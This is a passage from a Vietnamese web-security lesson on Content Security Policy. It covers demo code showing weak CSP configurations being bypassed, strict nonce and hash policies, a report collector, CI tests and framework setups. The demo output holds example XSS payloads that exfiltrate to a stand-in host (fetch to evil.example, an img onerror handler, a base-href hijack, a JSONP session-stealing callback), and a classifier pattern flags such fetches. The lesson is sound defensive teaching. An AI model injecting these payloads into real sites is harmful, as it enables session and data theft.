    <span class="tok-comment">// Trong CSP Level 2+, có nonce/hash hoặc 'strict-dynamic' =&gt; 'unsafe-inline' bị BỎ QUA</span>
    if (scriptSrc.includes("'unsafe-inline'") &amp;&amp; !hasNonceOrHash &amp;&amp; !hasStrictDynamic) {
      return { allowed: true, reason: "Allowed because 'unsafe-inline' is active without nonce/hash" };
    }
    return { allowed: false, reason: 'Blocked inline execution by script-src' };
  }

  <span class="tok-comment">// 2. External script (&lt;script src="..."&gt;)</span>
  if (event.kind === 'external-script') {
    if (event.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{event.nonce}'&#96;)) {
      return { allowed: true, reason: &#96;Matches 'nonce-&#36;{event.nonce}'&#96; };
    }
    <span class="tok-comment">// Khi bật 'strict-dynamic', trình duyệt BỎ QUA danh sách tên miền và 'self'</span>
    if (hasStrictDynamic) {
      if (event.dynamicallyInsertedByTrustedScript) {
        return { allowed: true, reason: "Trusted via 'strict-dynamic' propagation" };
      }
      return { allowed: false, reason: "Blocked: 'strict-dynamic' ignores host allowlists and 'self'" };
    }
    if (scriptSrc.includes("'self'") &amp;&amp; event.origin === event.pageOrigin) {
      return { allowed: true, reason: "Matches 'self' host allowlist" };
    }
    if (scriptSrc.includes(event.origin) || scriptSrc.includes('*')) {
      return { allowed: true, reason: &#96;Matches allowed host &#36;{event.origin}&#96; };
    }
    return { allowed: false, reason: &#96;Blocked external origin &#36;{event.origin}&#96; };
  }
  return { allowed: false, reason: 'Blocked by default' };
}</code></pre>

<div class="out">=== DEMO 1: 4 CAU HINH CSP YEU VA CACH KE TAN CONG VUOT QUA ===

Case 1: Khong co header CSP
  Header : (none)
  Attack : Injected &lt;script&gt;fetch("https://evil.example/steal")&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; No CSP header present

Case 2: Co CSP nhung bat 'unsafe-inline'
  Header : default-src 'self'; script-src 'self' 'unsafe-inline'
  Attack : Injected &lt;img src=x onerror="fetch('https://evil.example/steal')"&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Allowed because 'unsafe-inline' is active without nonce/hash

Case 3: Host allowlist cho phep CDN cong cong (co endpoint JSONP)
  Header : default-src 'self'; script-src 'self' https://cdn.example.test
  Attack : Injected &lt;script src="https://cdn.example.test/jsonp?callback=stealSession"&gt;&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Matches allowed host https://cdn.example.test

Case 4a: Nonce tinh (dung lai giua cac request)
  Header : script-src 'nonce-STATIC123456' 'strict-dynamic'
  Attack : Attacker doc nonce tinh tu response truoc -&gt; chen &lt;script nonce="STATIC123456"&gt;...&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Matches 'nonce-STATIC123456'

Case 4b: Co nonce + default-src nhung QUEN base-uri
  Header : default-src 'self'; script-src 'nonce-FreshOnce999' 'strict-dynamic'
  Attack : Injected &lt;base href=&quot;https://evil.example/&quot;&gt; de be lai &lt;script src="/app.js" nonce="FreshOnce999"&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; base-uri omitted (default-src does NOT cover base-uri)</div>

<p>Đọc kỹ từng dòng kết quả trên: ở Case 2, <code>'unsafe-inline'</code> để lọt ngay thẻ <code>&lt;img onerror&gt;</code>; ở Case 3, tin tưởng một CDN công cộng cho phép gọi thẳng endpoint JSONP độc; còn ở Case 4b, chỉ vì quên <code>base-uri 'none'</code> mà kẻ xấu vẫn bẻ lái được thẻ script có nonce dù đã khai báo <code>default-src 'self'</code>!</p>

<h4>Demo 2: Dựng Strict CSP bằng Nonce động + <code>'strict-dynamic'</code> và Hash SHA-256 cho trang tĩnh</h4>
<p>Bây giờ chạy <code>node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code>. Hãy quan sát toàn bộ 5 đòn tấn công ở Demo 1 đều bị chặn đứng — ĐỒNG THỜI để ý hai chi tiết thực chiến cực hay hiện ngay trên màn hình: (1) thẻ <code>/static/legacy.js</code> của chính mình quên gắn <code>nonce</code> bị chặn khi bật <code>'strict-dynamic'</code>; (2) chỉ cần thêm đúng <strong>một dấu cách</strong> ở cuối script tĩnh là mã băm SHA-256 đổi sạch và bị chặn ngay!</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs (các hàm lõi)</span>
<span class="tok-comment">// Chạy: node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</span>
import crypto from 'node:crypto';
import { evaluateCsp } from './01-lo-hong-csp-yeu-va-bo-qua.mjs';

<span class="tok-comment">// 1. Sinh nonce 128-bit an toàn mật mã mới cho MỖI phản hồi HTTP</span>
export function generateCspNonce() {
  return crypto.randomBytes(16).toString('base64');
}

<span class="tok-comment">// 2. Tạo header Strict CSP chuẩn production</span>
export function buildStrictNonceCsp(nonce, { reportOnly = false } = {}) {
  const directives = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#96;,
    <span class="tok-comment">// Gắn nonce cho &lt;style&gt;; nếu React inline style / thư viện UI cần, chỉ dùng 'unsafe-inline' tạm cho style khi script-src đã khoá chặt</span>
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' data: https://media.labflow.local",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "form-action 'self'",
    'report-uri /api/csp-report',
    'report-to csp-endpoint',
  ];
  return {
    headerName: reportOnly ? 'Content-Security-Policy-Report-Only' : 'Content-Security-Policy',
    headerValue: directives.join('; '),
  };
}

<span class="tok-comment">// 3. Tính mã băm SHA-256 khớp từng byte cho script nội tuyến của trang tĩnh</span>
export function computeScriptSha256(scriptBody) {
  const digest = crypto.createHash('sha256').update(scriptBody, 'utf8').digest('base64');
  return &#96;sha256-&#36;{digest}&#96;;
}</code></pre>

<div class="out">=== PHAN A: STRICT CSP VOI NONCE DONG + STRICT-DYNAMIC ===

Request 1 nonce (128 bits): GM9mPAv1Bo8t/+IbU8zhwQ==
Request 2 nonce (128 bits): MxMTcK4lCRpuxn3a+rkmfA==
Nonce trung nhau? KHONG (AN TOAN)
Header: Content-Security-Policy: default-src 'self'; script-src 'nonce-MxMTcK4lCRpuxn3a+rkmfA==' 'strict-dynamic'; style-src 'self' 'nonce-MxMTcK4lCRpuxn3a+rkmfA=='; img-src 'self' data: https://media.labflow.local; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; report-uri /api/csp-report; report-to csp-endpoint

[ALLOW] Hop le: &lt;script nonce=res2.nonce src="/static/app.js"&gt;
        -&gt; Matches 'nonce-MxMTcK4lCRpuxn3a+rkmfA=='
[ALLOW] Hop le: script con do app.js tao bang document.createElement('script')
        -&gt; Trusted via 'strict-dynamic' propagation
[BLOCK] Bay cau hinh: &lt;script src="/static/legacy.js"&gt; (QUEN gan nonce khi bat strict-dynamic)
        -&gt; Blocked: 'strict-dynamic' ignores host allowlists and 'self'
[BLOCK] Tan cong 1: Injected &lt;script&gt;alert(1)&lt;/script&gt; (khong co nonce)
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 2: Dung lai nonce cu cua Request 1 tren Request 2
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 3: Injected &lt;img src=x onerror="steal()"&gt;
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 4: Injected &lt;script src="https://cdn.example.test/jsonp?cb=pwn"&gt;
        -&gt; Blocked: 'strict-dynamic' ignores host allowlists and 'self'
[BLOCK] Tan cong 5: Injected &lt;base href=&quot;https://evil.example/&quot;&gt;
        -&gt; Blocked by base-uri 'none'

=== PHAN B: HASH-BASED CSP CHO TRANG TINH (SSG / NGINX) ===

Static CSP : default-src 'self'; script-src 'sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw=' 'strict-dynamic'; object-src 'none'; base-uri 'none'
[ALLOW] Script khop tung byte  : sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw= -&gt; Matches 'sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw='
[BLOCK] Them 1 dau cach cuoi  : sha256-rlAB+X4OEWw8BXp0jUHB4oYrHhgLxW5YY7Xm9q4aNWA= -&gt; Blocked inline execution by script-src
[BLOCK] Script XSS bi chen    : sha256-lduQifOzdFNR+fyo8sBmx1SipE+2KojLs81aWr4ELyE= -&gt; Blocked inline execution by script-src</div>

<h4>Demo 3: Bộ thu thập báo cáo Report-Only đã tăng cứng &amp; cổng kiểm duyệt trước khi bật Enforce</h4>
<p>Chạy <code>node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</code>. Quan sát cách endpoint chuẩn hoá CẢ hai định dạng <code>application/csp-report</code> (<code>report-uri</code> cũ) lẫn <code>application/reports+json</code> (<code>Reporting-Endpoints</code> / <code>report-to</code> mới), tự che <code>?token=...</code> khỏi <code>document-uri</code> trước khi ghi log, lọc bỏ nhiễu <code>chrome-extension://</code>, bật cảnh báo bảo mật với dấu hiệu inline XSS, chặn gói spam quá 8 KB, và báo <code>CHUA</code> sẵn sàng bật Enforce khi app vẫn còn lỗi nội tuyến chưa sửa:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs (logic thu thập lõi)</span>
<span class="tok-comment">// Chạy: node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</span>
const MAX_REPORT_BYTES = 8 * 1024;
const EXTENSION_PREFIXES = ['chrome-extension:', 'moz-extension:', 'safari-extension:', 'safari-web-extension:'];

export function redactUri(rawUri) {
  if (!rawUri || typeof rawUri !== 'string') return '(empty)';
  try {
    const u = new URL(rawUri);
    for (const key of ['token', 'code', 'key', 'email']) {
      if (u.searchParams.has(key)) u.searchParams.set(key, '[REDACTED]');
    }
    return u.toString();
  } catch {
    return rawUri.slice(0, 120);
  }
}

export function classifyReport(report) {
  if (EXTENSION_PREFIXES.some((p) =&gt; report.blockedUri.startsWith(p))) {
    return 'IGNORE_EXTENSION_NOISE';
  }
  if (report.blockedUri.includes('evil.example') || report.scriptSample.includes('fetch(')) {
    return 'SECURITY_ALERT';
  }
  return 'APP_BUG_FIX_BEFORE_ENFORCE';
}

export function normalizeCspReports(raw) {
  if (Buffer.byteLength(raw, 'utf8') &gt; MAX_REPORT_BYTES) throw new Error('REPORT_TOO_LARGE');
  const payload = JSON.parse(raw);
  const items = Array.isArray(payload) ? payload.filter(x =&gt; x?.type === 'csp-violation')
    .map(x =&gt; x.body) : [payload?.['csp-report']];
  return items.filter(x =&gt; x &amp;&amp; typeof x === 'object').map(x =&gt; ({
    documentUri: redactUri(x['document-uri'] ?? x.documentURL),
    blockedUri: String(x['blocked-uri'] ?? x.blockedURL ?? ''),
    scriptSample: String(x['script-sample'] ?? x.sample ?? '')
  }));
}</code></pre>

<div class="out">=== DEMO 3: REPORT-ONLY COLLECTOR &amp; DANH GIA SAN SANG ENFORCE ===

Header dang chay o Giai doan 2 (khong chan nguoi dung):
  Reporting-Endpoints: csp-endpoint="https://labflow.local/api/csp-report"
  Content-Security-Policy-Report-Only: default-src 'self'; script-src 'nonce-demo' 'strict-dynamic' 'report-sample'; object-src 'none'; base-uri 'none'; report-uri /api/csp-report; report-to csp-endpoint

Event 1 (legacy report-uri): Nut bam inline cua app cu chua bo onclick
  -&gt; [APP_BUG_FIX_BEFORE_ENFORCE] (csp-report (legacy)) directive=script-src-attr blocked=inline
     doc=https://labflow.local/rooms/B301?token=%5BREDACTED%5D sample="bookRoom(301)"

Event 2 (Reporting API): Extension trinh duyet cua nguoi dung tu chen script
  -&gt; [IGNORE_EXTENSION_NOISE] (reports+json (Reporting API)) directive=script-src-elem blocked=chrome-extension://abcdef123456/content-helper.js
     doc=https://labflow.local/dashboard

Event 3 (Reporting API): Dau hieu inline XSS co gang ro ri du lieu toi mien la
  -&gt; [SECURITY_ALERT] (reports+json (Reporting API)) directive=script-src-elem blocked=inline
     doc=https://labflow.local/comments sample="fetch("https://evil.example/exfil")"

Event 4 (Spam/DoS): Payload rac qua 8 KB gui vao endpoint bao cao
  -&gt; [REJECTED] Payload vuot gioi han 8192 bytes

--- Tong ket dot theo doi Report-Only ---
App bugs can sua truoc khi enforce : 1
Nhieu extension da loc bo          : 1
Canh bao bao mat (dieu tra ngay!)  : 1
Payload rac/qua co da chan         : 1
San sang chuyen sang Enforce?      : CHUA -&gt; sua het appBugs truoc!</div>

<h4>Demo 4: Bộ test hồi quy tự động cho CI (<code>node --test</code>)</h4>
<p>Header bảo mật rất dễ bị lỡ tay làm yếu đi khi ai đó sửa middleware hay thêm script theo dõi mới. Chạy <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> để khoá chặt các bất biến CSP trong CI:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</span>
<span class="tok-comment">// Chạy: node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseCsp, evaluateCsp } from './01-lo-hong-csp-yeu-va-bo-qua.mjs';
import { generateCspNonce, buildStrictNonceCsp, computeScriptSha256 } from './02-strict-csp-nonce-va-hash.mjs';
import { normalizeCspReports, classifyReport } from './03-report-only-va-trien-khai-dan.mjs';

test('1. Nonce sinh ra co it nhat 128 bit va khong trung nhau giua 2 request', () =&gt; {
  const n1 = generateCspNonce();
  const n2 = generateCspNonce();
  assert.notEqual(n1, n2);
  assert.ok(Buffer.from(n1, 'base64').length &gt;= 16);
  assert.ok(Buffer.from(n2, 'base64').length &gt;= 16);
});

test('2. Strict CSP bat buoc co object-src none, base-uri none, frame-ancestors none va khong co unsafe-eval', () =&gt; {
  const nonce = generateCspNonce();
  const { headerName, headerValue } = buildStrictNonceCsp(nonce);
  assert.equal(headerName, 'Content-Security-Policy');
  const csp = parseCsp(headerValue);
  assert.deepEqual(csp.get('object-src'), ["'none'"]);
  assert.deepEqual(csp.get('base-uri'), ["'none'"]);
  assert.deepEqual(csp.get('frame-ancestors'), ["'none'"]);
  assert.equal(csp.get('script-src')?.includes("'unsafe-eval'"), false);
  assert.equal(csp.get('script-src')?.includes("'unsafe-inline'"), false);
});

test('3. Only the matching nonce authorizes this inline script', () =&gt; {
  const nonce = generateCspNonce();
  const { headerValue } = buildStrictNonceCsp(nonce);
  const allowed = event =&gt; evaluateCsp(headerValue, event).allowed;
  assert.equal(allowed({ kind: 'inline-script', nonce }), true);
  for (const kind of ['inline-handler', 'inline-script', 'external-script', 'base-tag']) {
    assert.equal(allowed({ kind }), false);
  }
});

test('4. The static script hash covers every byte', () =&gt; {
  const text = 'bookRoom(301)';
  const header = "script-src '" + computeScriptSha256(text) + "'";
  const allows = body =&gt; evaluateCsp(header, {
    kind: 'inline-script', hash: computeScriptSha256(body)
  }).allowed;
  assert.equal(allows(text), true);
  assert.equal(allows(text + ' '), false);
});

test('5. Redact the query token and classify extension noise', () =&gt; {
  const url = 'https://labflow.local/rooms/B301?token=demo';
  const [legacy] = normalizeCspReports(JSON.stringify({
    'csp-report': { 'document-uri': url, 'blocked-uri': 'inline' }
  }));
  assert.equal(new URL(legacy.documentUri).searchParams.get('token'), '[REDACTED]');
  assert.equal(classifyReport(legacy), 'APP_BUG_FIX_BEFORE_ENFORCE');
  const [modern] = normalizeCspReports(JSON.stringify([
    { type: 'csp-violation', body: { blockedURL: 'chrome-extension:' } }
  ]));
  assert.equal(classifyReport(modern), 'IGNORE_EXTENSION_NOISE');
});

test('6. Reject reports larger than 8 KiB before parsing', () =&gt; {
  assert.throws(() =&gt; normalizeCspReports(' '.repeat(8193)), /REPORT_TOO_LARGE/);
});</code></pre>

<div class="out">✔ 1. Nonce sinh ra co it nhat 128 bit va khong trung nhau giua 2 request (0.551ms)
✔ 2. Strict CSP bat buoc co object-src none, base-uri none, frame-ancestors none va khong co unsafe-eval (0.477458ms)
✔ 3. Only the matching nonce authorizes this inline script (0.189375ms)
✔ 4. The static script hash covers every byte (0.32925ms)
✔ 5. Redact the query token and classify extension noise (0.235125ms)
✔ 6. Reject reports larger than 8 KiB before parsing (0.195542ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 58.943667</div>

<h4>Muốn thấy trình duyệt Chrome thật chặn script đỏ rực trong DevTools?</h4>
<p>Lưu máy chủ mini này trên máy của bạn (đoạn này không chạy trong bài; cùng hành vi với Demo 2 và Demo 3 ở trên), chạy <code>node csp-local-demo.mjs</code>, mở <code>http://127.0.0.1:18524/</code> bằng Chrome rồi bấm <strong>F12 → Console</strong> để nhìn Chrome chạy thẻ script có nonce và chặn đỏ rực thẻ script bị chèn — sau đó thử thêm <code>?mode=report-only</code> để thấy trình duyệt gửi báo cáo về terminal mà không chặn:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Minh hoạ server cục bộ mở trên Chrome (đoạn này không chạy trong bài; cùng hành vi với Demo 2 &amp; Demo 3)</span>
import http from 'node:http';
import crypto from 'node:crypto';

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1:18524');
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/csp-report') {
    let body = '';
    req.on('data', (chunk) =&gt; { if (body.length &lt; 8192) body += chunk; });
    req.on('end', () =&gt; {
      console.log('[CSP REPORT RECEIVED]', body);
      res.writeHead(204).end();
    });
    return;
  }

  const nonce = crypto.randomBytes(16).toString('base64');
  const headerName = url.searchParams.get('mode') === 'report-only'
    ? 'Content-Security-Policy-Report-Only'
    : 'Content-Security-Policy';
  const policy = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic' 'report-sample'&#96;,
    "object-src 'none'",
    "base-uri 'none'",
    'report-uri /api/csp-report',
  ].join('; ');

  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', [headerName]: policy });
  res.end(&#96;&lt;!doctype html&gt;&lt;html&gt;&lt;body&gt;
    &lt;h1&gt;Local CSP Demo (127.0.0.1:18524)&lt;/h1&gt;
    &lt;script nonce="&#36;{nonce}"&gt;console.log('ALLOWED: trusted script with matching nonce');&lt;/script&gt;
    &lt;script&gt;console.log('BLOCKED IN ENFORCE MODE: injected script without nonce');&lt;/script&gt;
  &lt;/body&gt;&lt;/html&gt;&#96;);
});

server.listen(18524, '127.0.0.1', () =&gt; console.log('Open http://127.0.0.1:18524/'));</code></pre>

<h3>6. Áp dụng thật trên Express, Next.js, Nginx và Spring Boot / Java</h3>
<p>Hiểu lý thuyết mới là một nửa; gắn nonce động gọn gàng vào đúng bộ công nghệ bạn đang dùng mới là nửa còn lại. Cả ba đoạn mã bên dưới là mã minh hoạ (không chạy trực tiếp trong bài vì cần framework; cùng hành vi sinh nonce và Report-Only như Demo 2 và Demo 3 ở trên).</p>

<h4>Express + Helmet (Node.js)</h4>
<p>Sinh nonce trong một middleware đầu chuỗi, cất vào <code>res.locals.cspNonce</code> (vùng nhớ tạm riêng cho từng request của Express), rồi để <code>helmet</code> nội suy động vào header cho mỗi phản hồi:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Minh hoạ cấu hình Express + Helmet (đoạn này không chạy trong bài; cùng hành vi với Demo 2)</span>
import crypto from 'node:crypto';
import express from 'express';
import helmet from 'helmet';

const app = express();

app.use((req, res, next) =&gt; {
  res.locals.cspNonce = crypto.randomBytes(16).toString('base64');
  next();
});

app.use(
  helmet.contentSecurityPolicy({
    useDefaults: false,
    reportOnly: process.env.CSP_REPORT_ONLY === 'true',
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: [(req, res) =&gt; &#96;'nonce-&#36;{res.locals.cspNonce}'&#96;, "'strict-dynamic'"],
      <span class="tok-comment">// Gắn nonce cho &lt;style&gt;; chỉ dùng 'unsafe-inline' tạm cho style nếu thư viện UI sinh thuộc tính style nội tuyến</span>
      styleSrc: ["'self'", (req, res) =&gt; &#96;'nonce-&#36;{res.locals.cspNonce}'&#96;],
      imgSrc: ["'self'", 'data:', 'https://media.yourapp.com'],
      connectSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
      formAction: ["'self'"],
      reportUri: ['/api/csp-report'],
    },
  })
);</code></pre>

<h4>Next.js App Router (<code>middleware.ts</code>) và Nginx</h4>
<p>Trong Next.js (xem thêm khoá <a href="/courses/nextjs">Next.js</a>), bạn sinh nonce trong <code>middleware.ts</code>, gắn vào cả header phản hồi <code>Content-Security-Policy</code> lẫn header request chuyển tiếp <code>x-nonce</code> để Server Component đọc lại bằng <code>(await headers()).get('x-nonce')</code> rồi truyền vào <code>&lt;Script nonce={nonce} /&gt;</code>. Luôn kèm <code>export const config = { matcher: [...] }</code> (theo tài liệu CSP chính thức của Next.js) để bỏ qua các tệp tĩnh (<code>_next/static</code>), ảnh tối ưu (<code>_next/image</code>), tuyến API và request prefetch. Ghi nhớ ba điểm thực tế quan trọng với Next.js: (1) đoạn mã dưới là bản rút gọn để làm điểm khởi đầu — ứng dụng Next.js thật dùng <code>style={{ ... }}</code> của React hay thư viện CSS-in-JS rất dễ vỡ nếu đặt cứng <code>style-src 'self'</code>, nên hãy gắn nonce cho thẻ <code>&lt;style&gt;</code> (hoặc chấp nhận <code>'unsafe-inline'</code> tạm thời riêng cho <code>style-src</code> sau khi đã khoá chặt <code>script-src</code>); (2) dùng nonce bắt buộc tuyến khớp matcher phải <strong>render động (dynamic rendering)</strong> vì mỗi request cần một nonce khác nhau (với trang giới thiệu tĩnh SSG, dùng hash hoặc header tĩnh ở nginx); (3) chạy <code>next dev</code> ở máy cá nhân cần <code>'unsafe-eval'</code> cho React Fast Refresh/source map — hãy khoá chặt bằng điều kiện <code>process.env.NODE_ENV === 'development'</code> để <strong>không bao giờ</strong> lọt lên production!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Bản rút gọn Next.js middleware.ts theo tài liệu CSP của Next.js (minh hoạ; không chạy trong bài)</span>
import { NextResponse } from 'next/server';

export function middleware(request) {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  const nonce = btoa(String.fromCharCode(...bytes));
  const isDev = process.env.NODE_ENV === 'development';

  const cspHeader = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#36;{isDev ? " 'unsafe-eval'" : ''}&#96;,
    <span class="tok-comment">// Gắn nonce cho &lt;style&gt;; app Next.js thật dùng React inline style có thể cần 'unsafe-inline' tạm riêng cho style-src</span>
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' blob: data: https://media.yourapp.com",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
  ].join('; ');

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set('x-nonce', nonce);
  requestHeaders.set('Content-Security-Policy', cspHeader);

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set('Content-Security-Policy', cspHeader);
  return response;
}

<span class="tok-comment">// Matcher chuẩn của Next.js: bỏ qua API, bundle tĩnh, tối ưu ảnh, favicon và request prefetch</span>
export const config = {
  matcher: [
    {
      source: '/((?!api|_next/static|_next/image|favicon.ico).*)',
      missing: [
        { type: 'header', key: 'next-router-prefetch' },
        { type: 'header', key: 'purpose', value: 'prefetch' },
      ],
    },
  ],
};</code></pre>

<p><em>Mẹo Nginx (xem thêm khoá <a href="/courses/nginx">Nginx</a>):</em> khi nginx làm reverse proxy (cổng trung gian) đẩy request động về Next.js hoặc Express, hãy để app Node chịu trách nhiệm phát <code>Content-Security-Policy</code> để nginx không gửi đè thêm một CSP tĩnh gây xung đột. Còn với trang HTML tĩnh phục vụ thẳng từ nginx, dùng <code>add_header Content-Security-Policy "default-src 'self'; script-src 'sha256-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;</code> — nhớ từ khoá <code>always</code> ở cuối để nginx gửi CSP trên cả các trang lỗi <code>4xx</code>/<code>5xx</code> (trang lỗi không có CSP có thể thành mục tiêu Reflected XSS!).</p>

<h4>Bên Spring Boot / Java: Spring Security 6+ kết hợp <code>OncePerRequestFilter</code> và Thymeleaf</h4>
<p>Nếu bạn làm backend Java (xem khoá <a href="/courses/spring-boot">Spring Boot</a>), Spring Security hỗ trợ CSP sẵn ngay trong nhân. Giải thích nhanh 3 khái niệm Java xuất hiện dưới đây: <code>@Component</code> đánh dấu lớp để Spring tự quản lý và nạp vào chuỗi lọc (filter chain), <code>OncePerRequestFilter</code> đảm bảo bộ lọc chạy đúng một lần cho mỗi HTTP request, và <code>SecureRandom</code> là bộ sinh số ngẫu nhiên an toàn mật mã của Java (tương đương <code>crypto.randomBytes</code> trong Node). Đoạn mã này chỉ để minh hoạ (không chạy trong bài; cùng cơ chế sinh nonce theo request như Demo 2 ở trên):</p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ bộ lọc sinh CSP nonce theo từng request trong Spring Boot / Spring Security 6+</span>
<span class="tok-comment">// (đoạn này không chạy trong bài; cùng mô hình nonce động như Demo 2)</span>
import jakarta.servlet.FilterChain;
import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.stereotype.Component;
import org.springframework.web.filter.OncePerRequestFilter;
import java.io.IOException;
import java.security.SecureRandom;
import java.util.Base64;

@Component
public class CspNonceFilter extends OncePerRequestFilter {
    private static final SecureRandom SECURE_RANDOM = new SecureRandom();

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        byte[] bytes = new byte[16]; // 128 bit
        SECURE_RANDOM.nextBytes(bytes);
        String nonce = Base64.getEncoder().encodeToString(bytes);

        <span class="tok-comment">// Truyền nonce xuống template Thymeleaf: &lt;script th:attr="nonce=&#36;{cspNonce}" src="/js/app.js"&gt;&lt;/script&gt;</span>
        req.setAttribute("cspNonce", nonce);

        String policy = "default-src 'self'; script-src 'nonce-" + nonce
                + "' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'";
        <span class="tok-comment">// Lúc triển khai dần, đổi tên header sang "Content-Security-Policy-Report-Only"</span>
        res.setHeader("Content-Security-Policy", policy);

        chain.doFilter(req, res);
    }
}

<span class="tok-comment">// Với CSP tĩnh không cần nonce động, Spring Security 6+ hỗ trợ cấu hình DSL trực tiếp:</span>
<span class="tok-comment">// http.headers(h -&gt; h.contentSecurityPolicy(csp -&gt; csp</span>
<span class="tok-comment">//     .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'")</span>
<span class="tok-comment">//     .reportOnly()));</span></code></pre>

<h3>7. Góc kẻ xấu: cách kiểm thử &amp; vượt CSP, sự cố thật và bài học từ dự án sinh viên</h3>

<h4>Cách kẻ tấn công (và kỹ sư bảo mật) dò và kiểm thử CSP</h4>
<p>Trước khi bắn payload XSS, kẻ tấn công chỉ cần chạy một lệnh xem header (<code>curl -sI https://target.example/ | grep -i content-security-policy</code>) hoặc mở thẻ Network trong Chrome DevTools, rồi dán header đó vào công cụ chấm điểm như <strong>Google CSP Evaluator</strong> (hoặc quét bằng <strong>OWASP ZAP</strong> — xem <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) để săn 5 sơ hở nhanh:</p>
<ol>
  <li>Có <code>'unsafe-inline'</code> đứng một mình hoặc <code>'unsafe-eval'</code> trong <code>script-src</code>.</li>
  <li>Có ký tự đại diện rộng (<code>*</code>, <code>https:</code>, <code>data:</code>) hoặc CDN công cộng chứa JSONP/AngularJS trong host allowlist của <code>script-src</code>.</li>
  <li>Nonce tĩnh hoặc bị cache (gọi tải lại trang 2 lần rồi so sánh chuỗi <code>nonce-</code> xem có giống hệt nhau không!).</li>
  <li>Thiếu <code>object-src 'none'</code> hoặc thiếu <code>base-uri 'none'</code>.</li>
  <li>Mở <code>connect-src</code> quá rộng hoặc quên <code>default-src</code> khiến dữ liệu đánh cắp tuồn ra máy chủ ngoài dễ dàng.</li>
</ol>

<h4>Sự cố thật ngoài đời (có nguồn kiểm chứng)</h4>
<ul>
  <li><strong>Vụ đánh cắp thẻ thanh toán British Airways / Magecart (tháng 8–9/2018):</strong> kẻ tấn công đã xâm nhập và chèn một đoạn JavaScript skimming gọn 22 dòng vào tệp thư viện Modernizr trên luồng thanh toán của British Airways, âm thầm thu thập thông tin thẻ thanh toán của hàng trăm nghìn khách hàng rồi gửi từ trình duyệt về một tên miền giả mạo gần giống tên hãng (<code>baways.com</code>). Cơ quan bảo vệ dữ liệu Anh (ICO) đã ra quyết định phạt lớn vào năm 2020. <strong>Bài học trung thực về CSP và SRI:</strong> vì tệp script bị sửa vẫn nằm trên origin tin cậy nên CSP vẫn cho nó chạy, và CSP không thể chặn mọi đường thoát dữ liệu (ví dụ skimmer vẫn gửi được dữ liệu qua điều hướng trang như <code>location.href = ...</code>, hoặc qua <code>new Image().src</code> / form POST nếu <code>img-src</code> hay <code>form-action</code> còn rộng). Kết hợp chặt <code>connect-src</code> + <code>img-src</code> + <code>form-action</code> giúp giảm đáng kể và phát hiện sớm exfiltration qua <code>fetch</code>/<code>XHR</code>, ảnh và form thông qua báo cáo vi phạm CSP — còn <strong>cách phòng từ gốc</strong> trước kiểu tấn công Magecart là gắn <strong>Subresource Integrity (<code>integrity="..."</code> / SRI)</strong> cho script bên thứ ba hoặc tự host và kiểm soát chặt toàn vẹn tệp script trên trang thanh toán.</li>
